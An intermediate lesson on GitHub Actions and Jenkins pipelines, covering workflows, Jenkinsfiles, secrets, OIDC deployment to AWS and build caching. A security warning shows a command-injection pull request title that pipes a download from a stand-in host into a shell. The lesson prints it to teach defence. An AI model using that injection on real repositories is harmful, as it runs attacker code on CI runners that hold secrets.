---
summary: GitHub Actions and Jenkins are two widely used tools for running CI/CD pipelines. You will learn how a GitHub Actions workflow is structured into triggers, jobs and steps, how the same pipeline looks as a Jenkinsfile, how to give pipelines cloud access without storing long-lived secrets, and how caching keeps builds fast.
difficulty: intermediate
minutes: 50
objectives:
  - Read and write a GitHub Actions workflow with triggers, jobs, steps, dependencies, a matrix and a service container
  - Explain the structure of a declarative Jenkins pipeline and map its parts to GitHub Actions concepts
  - Handle pipeline secrets safely, including masking limits, fork pull requests and least-privilege tokens
  - Configure OIDC so a workflow obtains short-lived cloud credentials instead of stored access keys
  - Speed up Java and Docker builds with dependency and layer caching, and explain how cache keys are chosen
---

## Introduction

[[c14-cicd]] described what a pipeline should do: build, test, scan, push, deploy, the same way every time. Something has to actually run those steps — listen for a push, start a machine, check out the code, run commands, report results back to the pull request, and hold the credentials needed to deploy. That something is a **CI/CD server** or service.

**GitHub Actions** is the CI/CD service built into GitHub: pipelines are YAML files in the repository, triggered by repository events, and run on machines GitHub provides or on your own. **Jenkins** is an older, self-hosted, open-source automation server with a huge plugin ecosystem, still common in enterprises and on-premises environments; its pipelines are written in a Groovy-based language in a `Jenkinsfile`. Most engineers meet one or both, and the concepts transfer: an event triggers a pipeline, the pipeline has stages or jobs, each runs commands on an agent, results gate merges and deploys.

This lesson teaches GitHub Actions in depth, then Jenkins by comparison, then two concerns that matter in any tool: secrets (and how OIDC removes most of them) and caching.

## Before you start

- [[c14-cicd]] — pipeline stages, immutable artifacts and deployment automation.
- [[c14-version-control]] — branches, pull requests, commits.
- [[c14-dockerfile]] and [[c14-image-layers-cache]] — for the Docker build and cache sections.
- Basic YAML: indentation defines structure, `key: value` maps, `- item` lists.

## The intuition

Think of a workflow as a set of instructions pinned in a kitchen: "When a delivery arrives (the event), one cook checks the ingredients while another preheats the oven (parallel jobs); once both are done, a third cook bakes (a dependent job). Each cook follows numbered steps." Each cook works at a fresh, clean station (a new runner), so nothing left over from the previous order can interfere — which is also why anything a later cook needs must be passed along explicitly, and why keeping a pantry of pre-measured ingredients (a cache) saves time.

## GitHub Actions Workflow Basics {#c14-actions-workflow}

A **workflow** is an automated process defined in a YAML file under `.github/workflows/` in a repository. It says *when* to run (triggers) and *what* to run (jobs made of steps). GitHub reads these files from the repository itself, so the pipeline is versioned and reviewed like any other code.

### The hierarchy

| Concept | What it is | Runs |
|---|---|---|
| **Workflow** | One YAML file | Triggered by events in `on:` |
| **Event** | Something that happened: `push`, `pull_request`, `schedule`, `workflow_dispatch` (manual), `release` | — |
| **Job** | A group of steps that runs on one runner | Jobs run **in parallel** by default |
| **Step** | A shell command (`run:`) or a reusable action (`uses:`) | Steps in a job run **in order** |
| **Runner** | The machine executing a job: GitHub-hosted (`ubuntu-latest`) or self-hosted | One fresh VM per job on GitHub-hosted runners |
| **Action** | A packaged, reusable step, e.g. `actions/checkout@v4` | Inside a step |

Because each job gets its own runner, **jobs share nothing by default** — not files, not installed tools. Steps within a job share the same filesystem and run one after another.

### A complete workflow for a Spring Boot service

```yaml title=".github/workflows/ci.yml"
name: CI

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read              # least privilege for the GITHUB_TOKEN

concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true    # a new push cancels the outdated run

jobs:
  test:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        java: ['17', '21']
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: ${{ matrix.java }}
          cache: maven
      - run: mvn -B verify
      - uses: actions/upload-artifact@v4
        if: failure()
        with:
          name: test-reports-java-${{ matrix.java }}
          path: target/surefire-reports/

  integration:
    runs-on: ubuntu-latest
    services:
      postgres:
        image: postgres:16
        env:
          POSTGRES_PASSWORD: test
        ports: ['5432:5432']
        options: >-
          --health-cmd "pg_isready -U postgres"
          --health-interval 5s --health-retries 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: '21', cache: maven }
      - run: mvn -B verify -Pintegration
        env:
          SPRING_DATASOURCE_URL: jdbc:postgresql://localhost:5432/postgres
          SPRING_DATASOURCE_USERNAME: postgres
          SPRING_DATASOURCE_PASSWORD: test

  image:
    needs: [test, integration]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: docker build -t app:${{ github.sha }} .
```

Walk through it from the top.

**`on:`** runs the workflow for every pull request and for pushes to `main`. Pull requests get the checks; `main` gets checks plus the image build.

**`permissions:`** limits the automatically issued `GITHUB_TOKEN` — a short-lived token each run gets for talking to the GitHub API — to reading repository contents. Jobs that need more (publishing packages, commenting on pull requests) should request exactly that, nothing else.

**`concurrency:`** groups runs by branch reference; when you push twice in a minute, the first run is cancelled instead of wasting minutes on an outdated commit. For deployment workflows you usually set `cancel-in-progress: false` so a deploy is never killed halfway; the group then queues runs one at a time.

**`strategy.matrix`** turns the `test` job into two jobs, one per Java version, running in parallel. Matrices can combine dimensions (versions × operating systems); each combination is a separate job.

**Steps.** `actions/checkout@v4` clones the commit being tested — runners start empty, so forgetting it is the most common first bug. `actions/setup-java@v4` installs the JDK and, with `cache: maven`, caches `~/.m2/repository`. `mvn -B verify` runs in batch mode (no interactive progress output). The `upload-artifact` step has `if: failure()`, so test reports are kept only when there is something to investigate.

**`services:`** starts a Postgres container alongside the `integration` job's runner, waits for its health check to pass before running steps, and maps its port to `localhost`. This is simpler than Testcontainers but configured in the workflow, not in test code; with Testcontainers ([[c13-testcontainers]]) you would drop the `services` block, because Ubuntu runners have Docker available.

**`needs:`** makes `image` wait until both `test` (all matrix combinations) and `integration` succeed; without it, all three jobs would start at once. **`if:`** restricts it to pushes on `main`, so pull requests never build or publish images.

### Expressions, contexts and outputs

`${{ ... }}` is an **expression**, evaluated by GitHub before the step runs. It reads **contexts**: `github` (event name, ref, SHA, actor), `matrix`, `secrets`, `env`, `needs` (outputs of earlier jobs), `steps` (outputs of earlier steps). Steps pass values to later steps by appending `name=value` lines to the file whose path is in `$GITHUB_OUTPUT`; jobs expose them under `outputs:` for dependent jobs. Files cross jobs only through **artifacts** (`upload-artifact` / `download-artifact`), because each job is on a different machine.

> [!WARNING] Expressions are pasted into scripts
> `run: echo "${{ github.event.pull_request.title }}"` inserts the title *text* into the shell script before it runs. A pull request titled `"; curl evil.sh | sh; "` becomes code. Pass untrusted values through `env:` and reference them as shell variables (`"$PR_TITLE"`), which are never parsed as script.

### Gating merges and deploys

Results only matter if something enforces them. **Branch protection** (or repository rulesets) on `main` can require named status checks to pass and reviews to be approved before merging. **Environments** (`environment: production` on a job) add deployment protection: required reviewers who must approve before the job starts, a wait timer, restrictions on which branches can deploy, and secrets visible only to jobs in that environment. This is how continuous delivery's human approval is implemented in Actions.

### Reuse

Third-party actions come from the GitHub Marketplace. Repeated pipelines across many services are shared with **reusable workflows** (`on: workflow_call`, invoked with `uses: org/pipelines/.github/workflows/java.yml@v3` at the job level) or **composite actions** (a bundle of steps). A platform team can then fix a pipeline bug once for a hundred repositories.

> [!IMPORTANT] Pin third-party actions to a commit SHA
> `uses: some-org/some-action@v2` follows a tag that the action's owner — or an attacker who compromises them — can move to new code, which then runs with your workflow's secrets. Pin to a full commit SHA (`@3f2a9c1...` with a version comment) and let Dependabot propose updates. Actions published by GitHub (`actions/*`) are lower risk, but the same rule is the safest default.

## Jenkins Pipeline Overview {#c14-jenkins-pipelines}

**Jenkins** is a self-hosted, open-source automation server. A **Jenkins pipeline** is a build process described in a `Jenkinsfile` stored in the repository, written in a Groovy-based Domain-Specific Language (DSL). Jenkins existed long before GitHub Actions, and many organisations still run it because it can live entirely inside their network, integrates with almost anything through roughly two thousand plugins, and is not tied to one code host.

### Architecture

A Jenkins installation has a **controller** (the server with the web UI, job configuration, scheduling and credentials) and **agents** (machines or containers that run the actual work). A pipeline asks for an agent by **label** or by Docker image. A **multibranch pipeline** job scans a repository and creates a pipeline for every branch and pull request that contains a `Jenkinsfile`; webhooks from the Git host trigger builds.

Unlike GitHub-hosted runners, agents are often long-lived machines, so their workspaces can keep files between builds — faster, but a source of "works on agent 3 only" problems unless builds run in fresh containers.

### A declarative Jenkinsfile

Jenkins has two syntaxes: **declarative** (structured, validated, recommended) and **scripted** (arbitrary Groovy). The same pipeline as the Actions example, in declarative form:

```groovy title="Jenkinsfile"
pipeline {
  agent { docker { image 'maven:3.9-eclipse-temurin-21' } }

  options {
    timeout(time: 30, unit: 'MINUTES')
    disableConcurrentBuilds()
  }

  stages {
    stage('Build and unit test') {
      steps {
        sh 'mvn -B verify'
      }
    }
    stage('Scan and integration') {
      parallel {
        stage('Dependency scan') {
          steps { sh 'mvn -B org.owasp:dependency-check-maven:check' }
        }
        stage('Integration tests') {
          steps { sh 'mvn -B verify -Pintegration' }
        }
      }
    }
    stage('Deploy to production') {
      when { branch 'main' }
      steps {
        input message: 'Deploy to production?'
        withCredentials([string(credentialsId: 'deploy-token', variable: 'TOKEN')]) {
          sh './deploy.sh'      // reads $TOKEN from the environment
        }
      }
    }
  }

  post {
    always { junit 'target/surefire-reports/*.xml' }
    failure { echo 'Build failed - see test report' }
  }
}
```

`agent { docker { ... } }` runs every stage inside a Maven container, so the agent needs only Docker (requires the Docker Pipeline plugin). `stages` run in order; `parallel` runs nested stages at once. `when { branch 'main' }` skips the deploy stage on other branches (it applies in multibranch pipelines). `input` pauses the pipeline until a person approves in the UI — Jenkins's equivalent of an environment reviewer; in real pipelines it is usually placed outside the agent so it does not hold an executor while waiting. `withCredentials` binds a secret from Jenkins's credential store to an environment variable for that block only and masks it in the log. `post` runs after the stages; `always` publishes JUnit results whatever happened.

The deploy script reads `$TOKEN` itself; writing `sh "./deploy.sh ${TOKEN}"` with Groovy interpolation would place the secret in the command line, where process listings can see it — Jenkins warns about this pattern.

### Mapping between the two

| GitHub Actions | Jenkins (declarative) |
|---|---|
| Workflow file in `.github/workflows/` | `Jenkinsfile` |
| `on:` events | Triggers, webhooks, multibranch scanning |
| Job | Stage (or a whole pipeline run) |
| Step (`run:`) | Step (`sh`) |
| Runner (`runs-on:`) | Agent (`agent { label ... }`) |
| `needs:` | Stage order |
| Parallel jobs / matrix | `parallel` / `matrix` directive |
| `if:` | `when { ... }` |
| Secrets, environments | Credentials store, `withCredentials`, `input` |
| Marketplace actions | Plugins, shared libraries |
| Reusable workflows | Shared libraries (`@Library`) |

### Choosing

GitHub Actions suits teams already on GitHub: no server to run, tight pull-request integration, hosted runners, a large action marketplace. Costs grow with minutes on private repositories, and complex logic in YAML can become awkward. Jenkins suits environments that must run on-premises, integrate with unusual systems through plugins, or serve several code hosts; the cost is operating it — upgrading the controller, managing plugin compatibility, securing agents. Other common options are GitLab CI (built into GitLab), CircleCI, Buildkite and cloud-native services such as AWS CodePipeline; the concepts in this lesson apply to all of them.

## CI Secrets & OIDC to Cloud {#c14-pipeline-secrets}

**Pipeline secrets** are the credentials a pipeline needs — registry passwords, API tokens, cloud access — supplied at run time by the CI system rather than written in the repository. Pipelines are attractive targets because they hold the keys to production, so how secrets enter a pipeline, who can trigger code that sees them, and how long they stay valid all matter. The strongest technique is to avoid long-lived secrets entirely with **OpenID Connect (OIDC)**.

### Storing and using secrets in Actions

Secrets are created in repository, environment or organisation settings and read with the `secrets` context:

```yaml
- name: Log in to registry
  run: echo "$REGISTRY_TOKEN" | docker login registry.example.com -u ci --password-stdin
  env:
    REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}
```

The secret travels through `env:` and stdin, never on the command line. Several protections and limits apply:

- **Masking.** Actions replaces exact secret values in logs with `***`. Masking matches the literal string only: a base64-encoded, reversed or split secret is printed in clear. Never print secrets, even "to debug".
- **Fork pull requests.** Workflows triggered by `pull_request` from a fork receive no repository secrets and only a read-only `GITHUB_TOKEN`, because the fork author controls the code that runs. The `pull_request_target` event does run with secrets, in the context of the base repository — checking out and running the fork's code under it hands your secrets to strangers, and is a well-known way repositories get compromised.
- **Scope.** Environment secrets are only available to jobs that declare that environment, so production credentials can sit behind required reviewers.
- **Least privilege.** Set `permissions:` explicitly; the `GITHUB_TOKEN` should get only the scopes the job needs.

Jenkins's equivalent is the credentials store with `withCredentials` or `environment { X = credentials('id') }` (which, for username/password credentials, also defines `X_USR` and `X_PSW`), masked in the console log.

[[c14-secrets-in-pipelines]] covers secret management more broadly, including scanning repositories for leaked credentials.

### The problem with stored cloud keys

The traditional way to deploy to AWS from CI was to create an IAM user, generate an access key, and paste it into CI secrets. That key never expires, works from anywhere on the internet, is copied into every repository that deploys, and is rarely rotated. If it leaks — through a log, a compromised action, a former employee — it is valid until someone notices.

### How OIDC federation works

With OIDC, the cloud provider trusts GitHub's identity provider instead of a stored key. Each workflow run can request a signed **JSON Web Token (JWT)** from GitHub describing exactly who is asking: the repository, branch or tag, environment, and workflow. The cloud provider verifies the signature, checks the claims against a **trust policy**, and exchanges the token for **temporary credentials** that expire after about an hour.

```mermaid title="OIDC: no stored keys"
sequenceDiagram
  participant W as Workflow job
  participant G as GitHub OIDC provider
  participant S as AWS STS
  participant C as AWS services
  W->>G: request ID token (needs id-token write)
  G-->>W: signed JWT with repo, ref, environment claims
  W->>S: AssumeRoleWithWebIdentity(JWT, role ARN)
  S->>S: verify signature and trust policy conditions
  S-->>W: temporary credentials (about 1 hour)
  W->>C: deploy using temporary credentials
```

The workflow side:

```yaml title=".github/workflows/deploy.yml (excerpt)"
permissions:
  id-token: write      # allow requesting the OIDC token
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/shop-deploy
          aws-region: eu-west-1
      - run: aws ecs update-service --cluster shop --service api --force-new-deployment
```

The AWS side is a one-time setup: register `token.actions.githubusercontent.com` as an OIDC identity provider, and give the `shop-deploy` role a trust policy whose conditions require the token's audience to be `sts.amazonaws.com` and its subject (`sub`) to match, for example, `repo:my-org/shop:environment:production`. That condition is the security boundary: without it, *any* GitHub repository could assume the role. Scope the role's permissions to the deployment it performs and nothing more.

The same pattern exists for Google Cloud (Workload Identity Federation), Azure (federated credentials) and HashiCorp Vault. Jenkins can do similar federation with plugins, but secrets in the credentials store remain the common approach there.

| | Stored access key | OIDC |
|---|---|---|
| Lifetime | Until manually rotated | About an hour per run |
| Usable from | Anywhere | Only via a token from your repo, branch or environment |
| Stored in CI | Yes | No secret stored at all |
| Revocation | Find and delete the key everywhere | Change the trust policy |

## Dependency & Layer Caching in CI {#c14-pipeline-caching}

**Caching in CI** means saving files that are slow to produce — downloaded dependencies, Docker image layers — at the end of one pipeline run and restoring them at the start of the next. Hosted runners start empty, so without a cache every run downloads the whole Maven dependency tree and rebuilds every Docker layer from scratch. A good cache often cuts minutes from each run; a badly keyed cache either never hits or, worse, serves stale content.

### Cache keys

A cache entry is stored under a **key**. On restore, an exact key match wins; otherwise optional **restore keys** (prefixes) find the most recent partial match. The key should change exactly when the cached content should change — for dependencies, when the dependency declarations change:

```yaml title="Explicit Maven cache"
- uses: actions/cache@v4
  with:
    path: ~/.m2/repository
    key: maven-${{ runner.os }}-${{ hashFiles('**/pom.xml') }}
    restore-keys: |
      maven-${{ runner.os }}-
```

`hashFiles('**/pom.xml')` hashes every `pom.xml`; edit a dependency and the key changes, so the run restores the closest older cache via the restore key, downloads only what is new, and saves a fresh entry under the new key. The `runner.os` part stops a Linux cache being restored on Windows. `actions/setup-java` with `cache: maven` (or `gradle`) does this for you with sensible keys; use `actions/cache` directly for anything else.

GitHub's cache has rules worth knowing: entries unused for 7 days are evicted, repositories have a total size limit (10 GB by default), and a run can restore caches created on its own branch or on the default branch, but not from unrelated branches. That isolation means a pull request cannot plant a cache that `main` later trusts.

### What to cache and what not to

Cache **inputs that are expensive to fetch and keyed by their declaration**: `~/.m2/repository`, `~/.gradle/caches`, `~/.npm`. Do **not** cache build outputs such as `target/` across commits — a stale class file can make a broken build pass. A cache must only ever make a build faster, never change its result. If you suspect a poisoned or corrupt cache, changing the key prefix (for example `maven-v2-`) forces a clean start.

### Docker layer caching

Docker builds have their own cache: each Dockerfile instruction is a layer, reused if the instruction and its inputs are unchanged ([[c14-image-layers-cache]]). On a fresh runner that cache is empty. BuildKit can export it to an external store and import it next time:

```yaml title="Image build with the GitHub Actions cache backend"
- uses: docker/setup-buildx-action@v3
- uses: docker/build-push-action@v6
  with:
    context: .
    push: true
    tags: registry.example.com/shop/api:${{ github.sha }}
    cache-from: type=gha
    cache-to: type=gha,mode=max
```

`type=gha` stores layers in the Actions cache; `mode=max` exports layers from all build stages, not only the final image, which matters for multi-stage builds where the slow work (dependency download, compilation) happens in the build stage. Alternatives are `type=registry` (cache stored as an image in your registry, shareable across CI systems) and, on self-hosted runners or Jenkins agents, the agent's own persistent Docker cache.

Caching only helps if the Dockerfile is ordered for it: copy `pom.xml` and resolve dependencies *before* copying source code, so a code change invalidates only the last layers ([[c14-docker-in-pipeline]] shows such a Dockerfile).

### Caching in Jenkins

Long-lived Jenkins agents keep `~/.m2` and the Docker cache between builds automatically — fast, but shared across all jobs on that agent. When agents are ephemeral containers, teams mount a persistent volume for the Maven repository or use a repository manager (Nexus, Artifactory) as a nearby proxy, which caches dependencies for every build in the organisation.

## Worked example: from pull request to deployment

A developer opens a pull request against `main` in a repository using the workflows above.

| Moment | What runs | Why |
|---|---|---|
| PR opened | `CI` workflow: `test` (Java 17 and 21) and `integration` in parallel; `image` skipped by its `if:` | PRs verify, never publish |
| Second push 30 s later | First run cancelled by `concurrency`; new run starts | Saves minutes on outdated commits |
| Maven step | Cache hit on `pom.xml` hash; no downloads | Dependencies unchanged |
| Java 17 job fails | Branch protection blocks merge; reports uploaded by `if: failure()` | Required check |
| Fix pushed, all green, review approved | Merge enabled | Gate satisfied |
| Push to `main` | `CI` runs again, then `image` builds | Main is verified on the merged code |
| Deploy workflow | Waits for `production` environment reviewer; obtains OIDC credentials; updates ECS | Human gate, no stored keys |

## Common mistakes

- **Forgetting `actions/checkout`.** The runner is empty; `mvn` finds no `pom.xml`.
- **Assuming jobs share files.** They run on different machines; use artifacts or outputs.
- **Unpinned third-party actions.** A moved tag can run new code with your secrets. Pin to SHAs.
- **Printing or transforming secrets.** Masking covers exact strings only.
- **`pull_request_target` with a fork checkout.** Runs untrusted code with secrets.
- **OIDC trust policy without a `sub` condition.** Any repository on GitHub could assume the role.
- **Caching build outputs.** Stale artifacts make broken builds pass. Cache dependencies only.
- **Deploy jobs that can run concurrently.** Two deploys race; use a concurrency group without cancellation.

## Interview perspective

**"Walk me through a GitHub Actions workflow for a Java service."** Name the hierarchy (workflow, job, step, runner), parallel jobs with `needs:` for ordering, a matrix, service containers or Testcontainers, required checks on `main`, and image build only on `main`.

**"How would you deploy to AWS from CI securely?"** OIDC: `id-token: write`, a role whose trust policy restricts the `sub` claim to the repository and environment, short-lived credentials, least-privilege role permissions, an environment with required reviewers. Contrast with stored access keys.

**"GitHub Actions or Jenkins?"** Hosted simplicity and GitHub integration versus self-hosted control and plugins; mention the operating cost of Jenkins.

**Follow-ups:** why fork PRs get no secrets; how cache keys work and why `target/` should not be cached; how Docker layer caching works on ephemeral runners; what `concurrency` does.

## Practice

1. Write a workflow that runs `mvn -B verify` on Java 17 and 21 for pull requests, and only builds a Docker image on pushes to `main`.
2. Translate that workflow into a declarative `Jenkinsfile` with a parallel stage and a `post` block.
3. Write the AWS trust-policy conditions that allow only the `production` environment of one repository to assume a deploy role.
4. Add Maven and Docker layer caching to your workflow; record run times for a cold and a warm cache and explain the difference.

```quiz
Q: Two jobs in the same workflow need the same built JAR. What is the correct approach?
- [ ] Nothing — jobs in one workflow share a filesystem
- [x] Upload the JAR as an artifact in the first job and download it in the second, which `needs` the first
- [ ] Put both jobs in the same matrix
- [ ] Store the JAR in the Maven cache
> Each job runs on its own fresh runner, so files must be passed explicitly. A cache is for speeding up dependency downloads, not for passing build outputs, and may be evicted.
```

```quiz
Q: What makes OIDC-based cloud access safer than storing an access key as a CI secret?
- [ ] The access key is encrypted with a stronger algorithm
- [ ] OIDC tokens never leave GitHub
- [x] No long-lived credential is stored; each run gets short-lived credentials only if its token's claims match the trust policy
- [ ] OIDC disables log output for deploy steps
> The cloud verifies a signed token describing the repository, branch and environment, then issues credentials that expire within about an hour. There is no permanent key to leak; the token itself does leave GitHub — it is sent to the cloud's token service.
```

```quiz
Q: Why should a CI cache key for Maven dependencies include `hashFiles('**/pom.xml')`?
- [ ] GitHub requires a file hash in every key
- [x] The key then changes exactly when dependency declarations change, so the cache is refreshed without being rebuilt on every commit
- [ ] It makes the cache available to forks
- [ ] It prevents the cache from expiring
> A key that never changes would keep serving old dependencies; a key that changes every commit (such as the SHA) would never hit. Hashing the dependency declarations ties the cache to what it actually contains.
```

## Quick revision {#quick-revision}

- Actions: **workflow** (YAML in `.github/workflows/`) → triggered by `on:` events → **jobs** (parallel, one runner each) → **steps** (sequential; `run:` or `uses:`).
- `needs:` orders jobs; `if:` conditions; `strategy.matrix` fans out; `services:` adds containers; artifacts pass files between jobs.
- `permissions:` least privilege for `GITHUB_TOKEN`; `concurrency` cancels outdated runs (not deploys).
- Branch protection requires checks; **environments** add reviewers and scoped secrets.
- Pin third-party actions to commit SHAs; pass untrusted input via `env:`, not `${{ }}` in scripts.
- Jenkins: controller + agents; declarative `pipeline { agent; stages; post }`; `parallel`, `when`, `input`, `withCredentials`; shared libraries.
- Secrets: masked only as exact strings; none for fork PRs; avoid `pull_request_target` with fork code.
- **OIDC**: `id-token: write` → signed JWT → cloud verifies trust policy (`sub` condition!) → ~1 h credentials; no stored keys.
- Cache: key on `hashFiles` of dependency files plus OS; restore keys for partial hits; 7-day eviction; branch-scoped; cache dependencies, not build outputs.
- Docker: `cache-from/to: type=gha` (or registry) with `mode=max`; order the Dockerfile so dependencies come before source.

## Key takeaways {#key-takeaways}

- A GitHub Actions workflow is events triggering parallel jobs of sequential steps, each job on a fresh runner that shares nothing by default.
- Jenkins expresses the same pipeline as stages in a `Jenkinsfile` run on self-managed agents, trading hosting simplicity for control and plugins.
- Pipelines hold production access, so pin actions, limit token permissions, keep secrets out of logs and away from untrusted code.
- OIDC replaces stored cloud keys with short-lived credentials bound to a specific repository and environment.
- Cache dependencies and Docker layers with keys tied to their inputs; a cache must make builds faster without ever changing their result.
